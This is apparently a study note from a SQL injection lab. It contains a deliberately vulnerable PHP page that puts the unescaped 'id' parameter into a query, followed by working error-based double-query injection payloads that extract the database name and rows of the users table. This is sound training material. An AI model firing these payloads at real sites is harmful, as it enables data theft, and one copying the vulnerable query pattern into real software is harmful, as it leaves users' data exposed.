# double-query-injection3.php

```bash
vim double-query-injection3.php
```

```php
<?php
// Include external file for database connection ($connection)
include("connection.php");
?>

<!DOCTYPE html>
<html>
<head>
<title>Double Query Injection</title>
</head>
<body>

<div style="margin-top:70px;color:#FFF; font-size:23px; text-align:center">
  <h1>
    <span class="style4">Double Query Injection</span> <br>
    <font size="3" color="#666666">

    <?php
    // Check if 'id' is present in the GET parameters
    if (isset($_GET['id'])) {

        // Get the input parameter from URL uncontrolled
        $id = $_GET['id'];

        // VULNERABLE: User input is used directly inside the SQL query as an atomic expression.
        // Putting ($id) in parentheses does NOT prevent SQL injection.
        $query = "SELECT * FROM users WHERE id=('$id') LIMIT 0,1";

        // Echo the query for visibility (Never do this in production!)
        // echo $query . "</br>";

        // Execute the SQL query on the database using the connection
        $result = mysqli_query($connection, $query);

        // If query fails, print the error and stop execution
        if (!$result) {
            die("Database Query Failed" . print_r(mysqli_error($connection)));
        }

        // Output a generic message, but does NOT print the actual database data
        while ($row = mysqli_fetch_assoc($result)) {
            echo '<font color="#0000ff">';
            echo "Your ID in Our Database<br>";
            echo "Your User Name in Our Database";
            echo "</font>";
        }
    }
    ?>
    </font>
  </h1>
</div>
</body>
</html>
```

## Double Query Injection Payloads

### Basic Injection Tests

- Access with closing parenthesis:

```bash
  http://192.0.2.239/sqli/double-query-injection3.php?id=1')
```

- Comment truncation for injection:

```bash
  http://192.0.2.239/sqli/double-query-injection3.php?id=1') --+
```

- Conditional TRUE statement:

```bash
  http://192.0.2.239/sqli/double-query-injection3.php?id=1') AND 1 --+
```

- Conditional FALSE statement:

```bash
  http://192.0.2.239/sqli/double-query-injection3.php?id=1') AND 0 --+
```

### Extract Current Database Name

```sql
http://192.0.2.239/sqli/double-query-injection3.php?id=1') AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select database()),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```


### Extract Data from Specific Column

- First row value of id column

```sql
http://192.0.2.239/sqli/double-query-injection3.php?id=1') AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select id from users limit 0,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

- Second row value of id column

```sql
http://192.0.2.239/sqli/double-query-injection3.php?id=1') AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select id from users limit 1,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

- First row value of name column

```sql
http://192.0.2.239/sqli/double-query-injection3.php?id=1') AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select name from users limit 0,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

- Second row value of name column

```sql
http://192.0.2.239/sqli/double-query-injection3.php?id=1') AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select name from users limit 1,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

## Related
- [[Double-Query-Injection(DQI)]] — concept behind this PoC
- [[Error-based-Basic-Injection]] — related error-based extraction
- [[Using-information_schema-for-SQL-Injection]] — schema queried in payloads
- [[Database-Enumeration]] — manual DB enumeration
- [[Sqlmap]] — automate double-query exploitation
